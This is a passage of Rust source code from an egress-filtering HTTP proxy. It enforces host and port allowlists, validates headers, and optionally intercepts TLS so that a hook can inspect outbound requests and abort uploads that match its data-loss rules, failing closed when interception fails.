                || !is_valid_header_name(&hdrs.method)
                || !is_valid_request_target(&hdrs.target)
            {
                let _ = send_forbidden(
                    tls_reader.get_mut(),
                    "invalid HTTP request produced by egress hook",
                )
                .await;
                break;
            }
            if state.enforce_port_allowlist && !state.connect_allowed_ports.contains(&hdrs.port) {
                let reason = "CONNECT port not allowed (only allowed ports)";
                state.record_policy_blocked(&hdrs.host, hdrs.port, reason);
                let _ = send_forbidden(tls_reader.get_mut(), reason).await;
                break;
            }
            if state.enforce_allowlist && !is_host_allowed(&hdrs.host, &state.allowlist) {
                let reason = "host not in egress allowlist";
                state.record_policy_blocked(&hdrs.host, hdrs.port, reason);
                let _ = send_forbidden(tls_reader.get_mut(), reason).await;
                break;
            }
            let upstream_addrs =
                match resolve_public_target(&hdrs.host, hdrs.port, &state, tunnel_deadline).await {
                    Ok(a) => a,
                    Err(reason) => {
                        state.record_policy_blocked(&hdrs.host, hdrs.port, reason);
                        let _ = send_forbidden(tls_reader.get_mut(), reason).await;
                        break;
                    }
                };
            let Some(mut upstream_tls) = connect_upstream_tls(
                &upstream_addrs,
                &hdrs.host,
                &state.tls_connector,
                tunnel_deadline,
            )
            .await
            else {
                let _ = send_bad_gateway_timed(
                    tls_reader.get_mut(),
                    state.idle_timeout,
                    tunnel_deadline,
                )
                .await;
                break;
            };

            let incoming_framing = if meta.is_chunked {
                IncomingBodyFraming::Chunked
            } else if let Some(len) = meta.content_length {
                IncomingBodyFraming::ContentLength(len)
            } else {
                IncomingBodyFraming::None
            };
            let outbound_framing =
                determine_streaming_outbound_framing(incoming_framing, &inspection_mode);
            let canonical_host = format_host_header(&hdrs.host, hdrs.port, true);
            let outbound_hdrs = format_streaming_outbound_headers(
                &hdrs,
                version,
                &canonical_host,
                outbound_framing,
            );

            if write_all_timed(
                &mut upstream_tls,
                outbound_hdrs.as_bytes(),
                state.idle_timeout,
                tunnel_deadline,
            )
            .await
            .is_err()
            {
                let _ = send_bad_gateway_timed(
                    tls_reader.get_mut(),
                    state.idle_timeout,
                    tunnel_deadline,
                )
                .await;
                break;
            }

            let has_nonempty_body = matches!(
                incoming_framing,
                IncomingBodyFraming::Chunked | IncomingBodyFraming::ContentLength(1..)
            );
            if client_expects_100
                && version == "HTTP/1.1"
                && has_nonempty_body
                && tls_reader.buffer().is_empty()
                && (write_all_timed(
                    tls_reader.get_mut(),
                    b"HTTP/1.1 100 Continue\r\n\r\n",
                    state.idle_timeout,
                    tunnel_deadline,
                )
                .await
                .is_err()
                    || flush_timed(tls_reader.get_mut(), state.idle_timeout, tunnel_deadline)
                        .await
                        .is_err())
            {
                drop(upstream_tls);
                break;
            }

            let stream_res = stream_framed_request_body(
                &mut tls_reader,
                &mut upstream_tls,
                incoming_framing,
                outbound_framing,
                inspection_mode,
                &hdrs.host,
                state.idle_timeout,
                tunnel_deadline,
            )
            .await;

            match stream_res {
                Ok(replacements_applied) => {
                    if replacements_applied > 0
                        && let Some(ref hook) = active_hook
                    {
                        hook.on_stream_body_rewritten(
                            hook_ctx.as_deref(),
                            &hdrs.host,
                            hdrs.port,
                            &original_target,
                            replacements_applied,
                        );
                    }
                }
                Err(StreamBodyError::Aborted {
                    deny,
                    matched_needle,
                }) => {
                    // Abort and drop the upstream TLS/TCP socket IMMEDIATELY before any matched
                    // bytes leave the host NIC.
                    drop(upstream_tls);
                    let log_target = original_target
                        .split('?')
                        .next()
                        .unwrap_or(&original_target);
                    tracing::warn!(
                        host = %hdrs.host,
                        port = hdrs.port,
                        target = %log_target,
                        deny = %deny,
                        "aborted streaming MITM egress upload before matched bytes reached upstream"
                    );
                    if let Some(ref hook) = active_hook {
                        hook.on_stream_aborted(
                            hook_ctx.as_deref(),
                            &hdrs.host,
                            hdrs.port,
                            &original_target,
                            &deny,
                            matched_needle.as_deref(),
                        );
                    }
                    let _ = send_forbidden(
                        tls_reader.get_mut(),
                        &format!("egress request rejected: {deny}"),
                    )
                    .await;
                    break;
                }
                Err(StreamBodyError::ClientMalformed) => {
                    drop(upstream_tls);
                    let _ = send_bad_request(tls_reader.get_mut()).await;
                    break;
                }
                Err(StreamBodyError::UpstreamIo) => {
                    drop(upstream_tls);
                    let _ = send_bad_gateway_timed(
                        tls_reader.get_mut(),
                        state.idle_timeout,
                        tunnel_deadline,
                    )
                    .await;
                    break;
                }
                Err(StreamBodyError::Timeout) => {
                    drop(upstream_tls);
                    break;
                }
            }

            let keep_alive = relay_http1_response(
                upstream_tls,
                tls_reader.get_mut(),
                &hdrs.method,
                meta.client_wants_close,
                state.idle_timeout,
                tunnel_deadline,
            )
            .await
            .unwrap_or(false);

            if !keep_alive {
                break;
            }
            continue;
        }

        let body = if meta.is_chunked {
            if client_expects_100
                && version == "HTTP/1.1"
                && tls_reader.buffer().is_empty()
                && (write_all_timed(
                    tls_reader.get_mut(),
                    b"HTTP/1.1 100 Continue\r\n\r\n",
                    state.idle_timeout,
                    tunnel_deadline,
                )
                .await
                .is_err()
                    || flush_timed(tls_reader.get_mut(), state.idle_timeout, tunnel_deadline)
                        .await
                        .is_err())
            {
                break;
            }
            let Some(bt) = step_timeout(state.idle_timeout, tunnel_deadline) else {
                break;
            };
            match tokio::time::timeout(
                bt,
                read_chunked_body(&mut tls_reader, MAX_REWRITE_BODY_BYTES),
            )
            .await
            {
                Ok(Ok(raw)) => raw,
                Ok(Err(ChunkedReadError::PayloadTooLarge)) => {
                    let _ = send_payload_too_large(tls_reader.get_mut()).await;
                    break;
                }
                _ => {
                    let _ = send_bad_request(tls_reader.get_mut()).await;
                    break;
                }
            }
        } else if let Some(len) = meta.content_length {
            if len > MAX_REWRITE_BODY_BYTES as u64 {
                let _ = send_payload_too_large(tls_reader.get_mut()).await;
                break;
            }
            if len > 0
                && client_expects_100
                && version == "HTTP/1.1"
                && tls_reader.buffer().is_empty()
                && (write_all_timed(
                    tls_reader.get_mut(),
                    b"HTTP/1.1 100 Continue\r\n\r\n",
                    state.idle_timeout,
                    tunnel_deadline,
                )
                .await
                .is_err()
                    || flush_timed(tls_reader.get_mut(), state.idle_timeout, tunnel_deadline)
                        .await
                        .is_err())
            {
                break;
            }
            let Some(bt) = step_timeout(state.idle_timeout, tunnel_deadline) else {
                break;
            };
            let mut raw = Vec::new();
            match tokio::time::timeout(
                bt,
                read_exact_incremental(&mut tls_reader, &mut raw, len as usize),
            )
            .await
            {
                Ok(Ok(())) => raw,
                _ => {
                    let _ = send_bad_request(tls_reader.get_mut()).await;
                    break;
                }
            }
        } else {
            Vec::new()
        };

        let mut egress_req = EgressHttpRequest {
            method: hdrs.method,
            target_host: hdrs.host,
            target_port: hdrs.port,
            request_target: hdrs.target,
            headers: hdrs.headers,
            body,
            upgrade_tls: true,
        };

        if let Some(hook) = active_hook
            && let Err(err) = hook.on_http_request(hook_ctx.as_deref(), &mut egress_req)
        {
            let _ = send_forbidden(
                tls_reader.get_mut(),
                &format!("egress request rejected: {err}"),
            )
            .await;
            break;
        }

        egress_req.target_host = normalize_fqdn_host(&egress_req.target_host).to_string();
        if egress_req.target_host.is_empty()
            || !is_valid_header_name(&egress_req.method)
            || !is_valid_request_target(&egress_req.request_target)
        {
            let _ = send_forbidden(
                tls_reader.get_mut(),
                "invalid HTTP request produced by egress hook",
            )
            .await;
            break;
        }

        if state.enforce_port_allowlist
            && !state
                .connect_allowed_ports
                .contains(&egress_req.target_port)
        {
            let reason = "CONNECT port not allowed (only allowed ports)";
            state.record_policy_blocked(&egress_req.target_host, egress_req.target_port, reason);
            let _ = send_forbidden(tls_reader.get_mut(), reason).await;
            break;
        }
        if state.enforce_allowlist && !is_host_allowed(&egress_req.target_host, &state.allowlist) {
            let reason = "host not in egress allowlist";
            state.record_policy_blocked(&egress_req.target_host, egress_req.target_port, reason);
            let _ = send_forbidden(tls_reader.get_mut(), reason).await;
            break;
        }
        let upstream_addrs = match resolve_public_target(
            &egress_req.target_host,
            egress_req.target_port,
            &state,
            tunnel_deadline,
        )
        .await
        {
            Ok(a) => a,
            Err(reason) => {
                state.record_policy_blocked(
                    &egress_req.target_host,
                    egress_req.target_port,
                    reason,
                );
                let _ = send_forbidden(tls_reader.get_mut(), reason).await;
                break;
            }
        };

        let Some(mut upstream_tls) = connect_upstream_tls(
            &upstream_addrs,
            &egress_req.target_host,
            &state.tls_connector,
            tunnel_deadline,
        )
        .await
        else {
            let _ =
                send_bad_gateway_timed(tls_reader.get_mut(), state.idle_timeout, tunnel_deadline)
                    .await;
            break;
        };

        let canonical_host =
            format_host_header(&egress_req.target_host, egress_req.target_port, true);
        let emit_content_length = had_body || !egress_req.body.is_empty();
        let outbound = format_hook_outbound_request(
            &egress_req,
            version,
            &canonical_host,
            emit_content_length,
        );

        if write_all_timed(
            &mut upstream_tls,
            outbound.as_bytes(),
            state.idle_timeout,
            tunnel_deadline,
        )
        .await
        .is_err()
        {
            let _ =
                send_bad_gateway_timed(tls_reader.get_mut(), state.idle_timeout, tunnel_deadline)
                    .await;
            break;
        }
        if emit_content_length
            && !egress_req.body.is_empty()
            && write_all_timed(
                &mut upstream_tls,
                &egress_req.body,
                state.idle_timeout,
                tunnel_deadline,
            )
            .await
            .is_err()
        {
            let _ =
                send_bad_gateway_timed(tls_reader.get_mut(), state.idle_timeout, tunnel_deadline)
                    .await;
            break;
        }
        if flush_timed(&mut upstream_tls, state.idle_timeout, tunnel_deadline)
            .await
            .is_err()
        {
            let _ =
                send_bad_gateway_timed(tls_reader.get_mut(), state.idle_timeout, tunnel_deadline)
                    .await;
            break;
        }

        let keep_alive = relay_http1_response(
            upstream_tls,
            tls_reader.get_mut(),
            &egress_req.method,
            meta.client_wants_close,
            state.idle_timeout,
            tunnel_deadline,
        )
        .await
        .unwrap_or(false);

        if !keep_alive {
            break;
        }
    }

    let shutdown_timeout = step_timeout(state.idle_timeout, tunnel_deadline)
        .unwrap_or(Duration::from_millis(250))
        .min(Duration::from_secs(1));
    let _ = tokio::time::timeout(shutdown_timeout, tls_reader.get_mut().shutdown()).await;
    Ok(())
}

async fn handle_client(stream: TcpStream, state: Arc<ProxyState>) -> std::io::Result<()> {
    let mut reader = BufReader::new(stream);
    let read_res = tokio::time::timeout(
        Duration::from_secs(HEADER_READ_TIMEOUT_SECS),
        read_header_lines(&mut reader),
    )
    .await;
    let Some(lines) = (match read_res {
        Ok(Ok(l)) => l,
        Ok(Err(e)) if e.kind() == std::io::ErrorKind::InvalidData => {
            let mut s = reader.into_inner();
            return send_bad_request(&mut s).await;
        }
        _ => return Ok(()),
    }) else {
        return Ok(());
    };
    let Some(first_line) = lines.first() else {
        let mut s = reader.into_inner();
        return send_bad_request(&mut s).await;
    };
    if let Some(ref expected) = state.expected_auth
        && !check_proxy_auth(&lines, expected)
    {
        let mut s = reader.into_inner();
        return send_proxy_auth_required(&mut s).await;
    }

    let req_line = strip_single_line_ending(first_line);
    if req_line.contains('\r') || req_line.contains('\n') || req_line.contains('\0') {
        let mut s = reader.into_inner();
        return send_bad_request(&mut s).await;
    }
    let mut parts = req_line.split_whitespace();
    let (Some(method), Some(target), Some(version)) = (parts.next(), parts.next(), parts.next())
    else {
        let mut s = reader.into_inner();
        return send_bad_request(&mut s).await;
    };
    if parts.next().is_some() || !is_valid_header_name(method) || !is_valid_http_version(version) {
        let mut s = reader.into_inner();
        return send_bad_request(&mut s).await;
    }

    if method.eq_ignore_ascii_case("CONNECT") {
        if parse_and_validate_headers(&lines[1..], version).is_err() {
            let mut s = reader.into_inner();
            return send_bad_request(&mut s).await;
        }
        let Some((host, port)) = parse_authority(target, 443) else {
            let reason = "invalid CONNECT target";
            state.record_policy_blocked(target, 0, reason);
            let mut s = reader.into_inner();
            return send_forbidden(&mut s, reason).await;
        };
        if state.enforce_port_allowlist && !state.connect_allowed_ports.contains(&port) {
            let reason = "CONNECT port not allowed (only allowed ports)";
            state.record_policy_blocked(&host, port, reason);
            let mut s = reader.into_inner();
            return send_forbidden(&mut s, reason).await;
        }
        if state.enforce_allowlist && !is_host_allowed(&host, &state.allowlist) {
            let reason = "host not in egress allowlist";
            state.record_policy_blocked(&host, port, reason);
            let mut s = reader.into_inner();
            return send_forbidden(&mut s, reason).await;
        }
        let tunnel_start = Instant::now();
        let tunnel_deadline = tunnel_start + state.max_tunnel_duration;
        let upstream_addrs = match resolve_public_target(&host, port, &state, tunnel_deadline).await
        {
            Ok(a) => a,
            Err(reason) => {
                state.record_policy_blocked(&host, port, reason);
                let mut s = reader.into_inner();
                return send_forbidden(&mut s, reason).await;
            }
        };

        let active_hook = state.request_hook.read().ok().and_then(|g| g.clone());
        let hook_ctx = state.hook_context.read().ok().and_then(|g| g.clone());
        if let Some(ref hook) = active_hook {
            match hook.connect_tls_server_config(hook_ctx.as_deref(), &host, port) {
                Ok(Some(server_config)) => {
                    let buffered = reader.buffer().to_vec();
                    let client = reader.into_inner();
                    return handle_mitm_connect(
                        client,
                        buffered,
                        host,
                        port,
                        server_config,
                        state,
                        tunnel_deadline,
                    )
                    .await;
                }
                Ok(None) => {}
                Err(err) => {
                    // Fail closed: NEVER silently fall back to an uninspected opaque CONNECT tunnel
                    // when TLS MITM certificate minting or policy evaluation fails.
                    tracing::warn!(
                        host = %host,
                        port = port,
                        error = %err,
                        "CONNECT TLS interception failed; failing closed"
                    );
                    let mut s = reader.into_inner();
                    return send_bad_gateway_timed(&mut s, state.idle_timeout, tunnel_deadline)
                        .await;
                }
            }
        }

        let Some(mut upstream) = connect_upstream(&upstream_addrs, tunnel_deadline).await else {
            let mut s = reader.into_inner();
            return send_bad_gateway_timed(&mut s, state.idle_timeout, tunnel_deadline).await;
        };
        let buffered = reader.buffer().to_vec();
        let mut client = reader.into_inner();
        write_all_timed(
            &mut client,
            b"HTTP/1.1 200 Connection Established\r\n\r\n",
            state.idle_timeout,
            tunnel_deadline,
        )
        .await?;
        flush_timed(&mut client, state.idle_timeout, tunnel_deadline).await?;
        if state.enforce_allowlist {
            let Some(hello_timeout) = step_timeout(
                state
                    .idle_timeout
                    .min(Duration::from_secs(HEADER_READ_TIMEOUT_SECS)),
                tunnel_deadline,
            ) else {
                let _ = client.shutdown().await;
                return Ok(());
            };
            match read_and_verify_connect_client_hello(&mut client, buffered, &host, hello_timeout)
                .await
            {
                Ok(client_hello_wire) => {
                    if !client_hello_wire.is_empty() {
                        write_all_timed(
                            &mut upstream,
                            &client_hello_wire,
                            state.idle_timeout,
                            tunnel_deadline,
                        )
                        .await?;
                    }
                }
                Err(ClientHelloError::TimeoutOrEof) => {
                    let _ = client.shutdown().await;
                    return Ok(());
                }
                Err(ClientHelloError::Rejected(reason)) => {
                    state.record_policy_blocked(&host, port, reason);
                    tracing::warn!(
                        host = %host,
                        port = port,
                        reason = reason,
                        "opaque CONNECT rejected by TLS ClientHello SNI verification"
                    );
                    // Emit TLS fatal unrecognized_name alert (best-effort) and close without
                    // forwarding any bytes upstream.
                    let _ = write_all_timed(
                        &mut client,
                        &[0x15, 0x03, 0x03, 0x00, 0x02, 0x02, 0x70],
                        state.idle_timeout,
                        tunnel_deadline,
                    )
                    .await;
                    let _ = client.shutdown().await;
                    return Ok(());
                }
            }
            let remaining_max = state
                .max_tunnel_duration
                .saturating_sub(tunnel_start.elapsed());
            if remaining_max.is_zero() {
                let _ = client.shutdown().await;
                return Ok(());
            }
            relay_with_timeouts(client, upstream, state.idle_timeout, remaining_max).await;
            return Ok(());
        }
        if !buffered.is_empty() {
            write_all_timed(
                &mut upstream,
                &buffered,
                state.idle_timeout,
                tunnel_deadline,
            )
            .await?;
        }
        let remaining_max = state
            .max_tunnel_duration
            .saturating_sub(tunnel_start.elapsed());
        if remaining_max.is_zero() {
            let _ = client.shutdown().await;
            return Ok(());
        }
        relay_with_timeouts(client, upstream, state.idle_timeout, remaining_max).await;
        return Ok(());
    }

    let Some((host, port, path)) = parse_http_proxy_target(target) else {
        let reason = "only absolute HTTP URLs or CONNECT are allowed";
        state.record_policy_blocked(target, 0, reason);
        let mut s = reader.into_inner();
        return send_forbidden(&mut s, reason).await;
    };
    if !is_valid_request_target(&path) {
        let mut s = reader.into_inner();
        return send_bad_request(&mut s).await;
    }
    if state.enforce_port_allowlist && !state.allowed_ports.contains(&port) {
        let reason = "HTTP port not allowed (only allowed ports)";
        state.record_policy_blocked(&host, port, reason);
        let mut s = reader.into_inner();
        return send_forbidden(&mut s, reason).await;
    }
    if state.enforce_allowlist && !is_host_allowed(&host, &state.allowlist) {
        let reason = "host not in egress allowlist";
        state.record_policy_blocked(&host, port, reason);
        let mut s = reader.into_inner();
        return send_forbidden(&mut s, reason).await;
    }

    // Validate all incoming client headers up front, rejecting embedded `\r`, `\n`, `\0`,
    // whitespace before `:`, duplicate `Host`, dual CL+TE, non-chunked TE, or invalid field
    // names in BOTH hook and non-hook pass-through paths.
    let Ok(meta) = parse_and_validate_headers(&lines[1..], version) else {
        let mut s = reader.into_inner();
        return send_bad_request(&mut s).await;
    };

    let tunnel_deadline = Instant::now() + state.max_tunnel_duration;
    let upstream_addrs = match resolve_public_target(&host, port, &state, tunnel_deadline).await {
        Ok(a) => a,
        Err(reason) => {
            state.record_policy_blocked(&host, port, reason);
            let mut s = reader.into_inner();
            return send_forbidden(&mut s, reason).await;
        }
    };

    let active_hook = state.request_hook.read().ok().and_then(|g| g.clone());
    let client_expects_100 = headers_expect_100_continue(&meta.headers);

    if let Some(hook) = active_hook {
        let had_body = meta.is_chunked || meta.content_length.is_some();
        let mut headers = Vec::new();
        for (name, val) in &meta.headers {
            let lname = name.to_ascii_lowercase();
            if lname == "host"
                || lname == "content-length"
                || lname == "transfer-encoding"
                || is_standard_hop_by_hop_header(&lname)
                || meta.hop_by_hop.iter().any(|h| h == &lname)
            {
                continue;
            }
            headers.push(((*name).to_string(), (*val).to_string()));
        }

        let hook_ctx = state.hook_context.read().ok().and_then(|g| g.clone());
        let original_target = path.clone();
        let mut hdrs = EgressHttpHeaders {
            method: method.to_string(),
            target: path,
            host: host.clone(),
            port,
            headers,
            content_length: meta.content_length,
            chunked: meta.is_chunked,
            upgrade_tls: false,
        };

        let inspection_mode = match hook.on_http_headers(hook_ctx.as_deref(), &mut hdrs) {
            Ok(mode) => mode,
            Err(deny) => {
                let mut s = reader.into_inner();
                return send_forbidden(&mut s, &format!("egress request rejected: {deny}")).await;
            }
        };

        if !matches!(inspection_mode, BodyInspectionMode::Buffered) {
            hdrs.host = normalize_fqdn_host(&hdrs.host).to_string();
            if hdrs.host.is_empty()
                || !is_valid_header_name(&hdrs.method)
                || !is_valid_request_target(&hdrs.target)
            {
                let mut s = reader.into_inner();
                return send_forbidden(&mut s, "invalid HTTP request produced by egress hook")
                    .await;
            }

            let effective_host = hdrs.host.clone();
            let effective_port = if hdrs.upgrade_tls && hdrs.port == 80 && port == 80 {
                443
            } else {
                hdrs.port
            };
            hdrs.port = effective_port;

            let final_upstream_addrs = if effective_host != host || effective_port != port {
                if state.enforce_port_allowlist && !state.allowed_ports.contains(&effective_port) {
                    let reason = "HTTP port not allowed (only allowed ports)";
                    state.record_policy_blocked(&effective_host, effective_port, reason);
                    let mut s = reader.into_inner();
                    return send_forbidden(&mut s, reason).await;
                }
                if state.enforce_allowlist && !is_host_allowed(&effective_host, &state.allowlist) {
                    let reason = "host not in egress allowlist";
                    state.record_policy_blocked(&effective_host, effective_port, reason);
                    let mut s = reader.into_inner();
                    return send_forbidden(&mut s, reason).await;
                }
                match resolve_public_target(
                    &effective_host,
                    effective_port,
                    &state,
                    tunnel_deadline,
                )
                .await
                {
                    Ok(a) => a,
                    Err(reason) => {
                        state.record_policy_blocked(&effective_host, effective_port, reason);
                        let mut s = reader.into_inner();
                        return send_forbidden(&mut s, reason).await;
                    }
                }
            } else {
                upstream_addrs
            };

            let incoming_framing = if meta.is_chunked {
                IncomingBodyFraming::Chunked
            } else if let Some(len) = meta.content_length {
                IncomingBodyFraming::ContentLength(len)
            } else {
                IncomingBodyFraming::None
            };
            let outbound_framing =
                determine_streaming_outbound_framing(incoming_framing, &inspection_mode);
            let canonical_host =
                format_host_header(&effective_host, effective_port, hdrs.upgrade_tls);
            let outbound_hdrs = format_streaming_outbound_headers(
                &hdrs,
                version,
                &canonical_host,
                outbound_framing,
            );
            let client_version = version.to_string();

            #[allow(clippy::too_many_arguments)]
            async fn run_plain_stream<U>(
                mut reader: BufReader<TcpStream>,
                mut upstream: U,
                outbound_hdrs: String,
                incoming_framing: IncomingBodyFraming,
                outbound_framing: OutboundBodyFraming,
                inspection_mode: BodyInspectionMode,
                hdrs: EgressHttpHeaders,
                original_target: String,
                client_expects_100: bool,
                client_version: String,
                hook: Arc<dyn EgressRequestHook>,
                hook_ctx: Option<String>,
                state: Arc<ProxyState>,
                tunnel_deadline: Instant,
            ) -> std::io::Result<()>
            where
                U: AsyncRead + AsyncWrite + Unpin,
            {
                if write_all_timed(
                    &mut upstream,
                    outbound_hdrs.as_bytes(),
                    state.idle_timeout,
                    tunnel_deadline,
                )
                .await
                .is_err()
                {
                    let mut s = reader.into_inner();
                    return send_bad_gateway_timed(&mut s, state.idle_timeout, tunnel_deadline)
                        .await;
                }
                let has_nonempty_body = matches!(
                    incoming_framing,
                    IncomingBodyFraming::Chunked | IncomingBodyFraming::ContentLength(1..)
                );
                if client_expects_100
                    && client_version == "HTTP/1.1"
                    && has_nonempty_body
                    && reader.buffer().is_empty()
                    && (write_all_timed(
                        reader.get_mut(),
                        b"HTTP/1.1 100 Continue\r\n\r\n",
                        state.idle_timeout,
                        tunnel_deadline,
                    )
                    .await
                    .is_err()
                        || flush_timed(reader.get_mut(), state.idle_timeout, tunnel_deadline)
                            .await
                            .is_err())
                {
                    drop(upstream);
                    return Ok(());
                }
                match stream_framed_request_body(
                    &mut reader,
                    &mut upstream,
                    incoming_framing,
                    outbound_framing,
                    inspection_mode,
                    &hdrs.host,
                    state.idle_timeout,
                    tunnel_deadline,
                )
                .await
                {
                    Ok(replacements_applied) => {
                        if replacements_applied > 0 {
                            hook.on_stream_body_rewritten(
                                hook_ctx.as_deref(),
                                &hdrs.host,
                                hdrs.port,
                                &original_target,
                                replacements_applied,
                            );
                        }
                    }
                    Err(StreamBodyError::Aborted {
                        deny,
                        matched_needle,
                    }) => {
                        drop(upstream);
                        let log_target = original_target
                            .split('?')
                            .next()
                            .unwrap_or(&original_target);
                        tracing::warn!(
                            host = %hdrs.host,
                            port = hdrs.port,
                            target = %log_target,
                            deny = %deny,
                            "aborted streaming plain-HTTP egress upload before matched bytes reached upstream"
                        );
                        hook.on_stream_aborted(
                            hook_ctx.as_deref(),
                            &hdrs.host,
                            hdrs.port,
                            &original_target,
                            &deny,
                            matched_needle.as_deref(),
                        );
                        let mut s = reader.into_inner();
                        return send_forbidden(&mut s, &format!("egress request rejected: {deny}"))
                            .await;
                    }
                    Err(StreamBodyError::ClientMalformed) => {
                        drop(upstream);
                        let mut s = reader.into_inner();
                        return send_bad_request(&mut s).await;
                    }
                    Err(StreamBodyError::UpstreamIo) => {
                        drop(upstream);
                        let mut s = reader.into_inner();
                        return send_bad_gateway(&mut s).await;
                    }
                    Err(StreamBodyError::Timeout) => {
                        drop(upstream);
                        return Ok(());
                    }
                }
                let remaining_max = tunnel_deadline
                    .checked_duration_since(Instant::now())
                    .unwrap_or(Duration::from_millis(1));
                let client = reader.into_inner();
                // ALWAYS use response-only relay so pipelined bytes can NEVER bypass DLP.
                relay_response_only_with_timeouts(
                    client,
                    upstream,
                    state.idle_timeout,
                    remaining_max,
                )
                .await;
                Ok(())
            }

            if hdrs.upgrade_tls {
                let Some(upstream_tls) = connect_upstream_tls(
                    &final_upstream_addrs,
                    &effective_host,
                    &state.tls_connector,
                    tunnel_deadline,
                )
                .await
                else {
                    let mut s = reader.into_inner();
                    return send_bad_gateway_timed(&mut s, state.idle_timeout, tunnel_deadline)
                        .await;
                };
                return run_plain_stream(
                    reader,
                    upstream_tls,
                    outbound_hdrs,
                    incoming_framing,
                    outbound_framing,
                    inspection_mode,
                    hdrs,
                    original_target,
                    client_expects_100,
                    client_version,
                    hook,
                    hook_ctx,
                    state,
                    tunnel_deadline,
                )
                .await;
            }

            let Some(upstream) = connect_upstream(&final_upstream_addrs, tunnel_deadline).await
            else {
                let mut s = reader.into_inner();
                return send_bad_gateway_timed(&mut s, state.idle_timeout, tunnel_deadline).await;
            };
            return run_plain_stream(
                reader,
                upstream,
                outbound_hdrs,
                incoming_framing,
                outbound_framing,
                inspection_mode,
                hdrs,
                original_target,
                client_expects_100,
                client_version,
                hook,
                hook_ctx,
                state,
                tunnel_deadline,
            )
            .await;
        }

        let body = if meta.is_chunked {
            if client_expects_100
                && version == "HTTP/1.1"
                && reader.buffer().is_empty()
                && (write_all_timed(
                    reader.get_mut(),
                    b"HTTP/1.1 100 Continue\r\n\r\n",
                    state.idle_timeout,
                    tunnel_deadline,
                )
                .await
                .is_err()
                    || flush_timed(reader.get_mut(), state.idle_timeout, tunnel_deadline)
                        .await
                        .is_err())
            {
                return Ok(());
            }
            let Some(bt) = step_timeout(state.idle_timeout, tunnel_deadline) else {
                return Ok(());
            };
            let read_res =
                tokio::time::timeout(bt, read_chunked_body(&mut reader, MAX_REWRITE_BODY_BYTES))
                    .await;
            match read_res {
                Ok(Ok(raw)) => raw,
                Ok(Err(ChunkedReadError::PayloadTooLarge)) => {
                    let mut s = reader.into_inner();
                    return send_payload_too_large(&mut s).await;
                }
                _ => {
                    let mut s = reader.into_inner();
                    return send_bad_request(&mut s).await;
                }
            }
        } else if let Some(len) = meta.content_length {
            if len > MAX_REWRITE_BODY_BYTES as u64 {
                let mut s = reader.into_inner();
                return send_payload_too_large(&mut s).await;
            }
            if len > 0
                && client_expects_100
                && version == "HTTP/1.1"
                && reader.buffer().is_empty()
                && (write_all_timed(
                    reader.get_mut(),
                    b"HTTP/1.1 100 Continue\r\n\r\n",
                    state.idle_timeout,
                    tunnel_deadline,
                )
                .await
                .is_err()
                    || flush_timed(reader.get_mut(), state.idle_timeout, tunnel_deadline)
                        .await
                        .is_err())
            {
                return Ok(());
            }
            let Some(bt) = step_timeout(state.idle_timeout, tunnel_deadline) else {
                return Ok(());
            };
            let mut raw = Vec::new();
            let read_res = tokio::time::timeout(
                bt,
                read_exact_incremental(&mut reader, &mut raw, len as usize),
            )
            .await;
            match read_res {
                Ok(Ok(())) => raw,
                _ => {
                    let mut s = reader.into_inner();
                    return send_bad_request(&mut s).await;
                }
            }
        } else {
            Vec::new()
        };

        let mut egress_req = EgressHttpRequest {
            method: hdrs.method,
            target_host: hdrs.host,
            target_port: hdrs.port,
            request_target: hdrs.target,
            headers: hdrs.headers,
            body,
            upgrade_tls: hdrs.upgrade_tls,
        };

        if let Err(err) = hook.on_http_request(hook_ctx.as_deref(), &mut egress_req) {
            let mut s = reader.into_inner();
            return send_forbidden(&mut s, &format!("egress request rejected: {err}")).await;
        }

        egress_req.target_host = normalize_fqdn_host(&egress_req.target_host).to_string();
        if egress_req.target_host.is_empty()
            || !is_valid_header_name(&egress_req.method)
            || !is_valid_request_target(&egress_req.request_target)
        {
            let mut s = reader.into_inner();
            return send_forbidden(&mut s, "invalid HTTP request produced by egress hook").await;
        }

        let effective_host = egress_req.target_host.clone();
        let effective_port = if egress_req.upgrade_tls && egress_req.target_port == 80 && port == 80
        {
            443
        } else {
            egress_req.target_port
        };

        let final_upstream_addrs = if effective_host != host || effective_port != port {
            if state.enforce_port_allowlist && !state.allowed_ports.contains(&effective_port) {
                let reason = "HTTP port not allowed (only allowed ports)";
                state.record_policy_blocked(&effective_host, effective_port, reason);
                let mut s = reader.into_inner();
                return send_forbidden(&mut s, reason).await;
            }
            if state.enforce_allowlist && !is_host_allowed(&effective_host, &state.allowlist) {
                let reason = "host not in egress allowlist";
                state.record_policy_blocked(&effective_host, effective_port, reason);
                let mut s = reader.into_inner();
                return send_forbidden(&mut s, reason).await;
            }
            match resolve_public_target(&effective_host, effective_port, &state, tunnel_deadline)
                .await
            {
                Ok(a) => a,
                Err(reason) => {
                    state.record_policy_blocked(&effective_host, effective_port, reason);
                    let mut s = reader.into_inner();
                    return send_forbidden(&mut s, reason).await;
                }
            }
        } else {
            upstream_addrs
        };

        let canonical_host =
            format_host_header(&effective_host, effective_port, egress_req.upgrade_tls);
        let emit_content_length = had_body || !egress_req.body.is_empty();
        let outbound = format_hook_outbound_request(
            &egress_req,
            version,
            &canonical_host,
            emit_content_length,
        );

        // ALWAYS use response-only relay after writing the inspected request + body so
        // pipelined or trailing raw client bytes can NEVER bypass `EgressRequestHook` / DLP.
        if egress_req.upgrade_tls {
            let Some(mut upstream_tls) = connect_upstream_tls(
                &final_upstream_addrs,
                &effective_host,
                &state.tls_connector,
                tunnel_deadline,
            )
            .await
            else {
                let mut s = reader.into_inner();
                return send_bad_gateway_timed(&mut s, state.idle_timeout, tunnel_deadline).await;
            };

            write_all_timed(
                &mut upstream_tls,
                outbound.as_bytes(),
                state.idle_timeout,
                tunnel_deadline,
            )
            .await?;
            if emit_content_length && !egress_req.body.is_empty() {
                write_all_timed(
                    &mut upstream_tls,
                    &egress_req.body,
                    state.idle_timeout,
                    tunnel_deadline,
                )
                .await?;
            }
            flush_timed(&mut upstream_tls, state.idle_timeout, tunnel_deadline).await?;
            let remaining_max = tunnel_deadline
                .checked_duration_since(Instant::now())
                .unwrap_or(Duration::from_millis(1));
            let client = reader.into_inner();
            relay_response_only_with_timeouts(
                client,
                upstream_tls,
                state.idle_timeout,
                remaining_max,
            )
            .await;
            return Ok(());
        }

        let Some(mut upstream) = connect_upstream(&final_upstream_addrs, tunnel_deadline).await
        else {
            let mut s = reader.into_inner();
            return send_bad_gateway_timed(&mut s, state.idle_timeout, tunnel_deadline).await;
        };

        write_all_timed(
            &mut upstream,
            outbound.as_bytes(),
            state.idle_timeout,
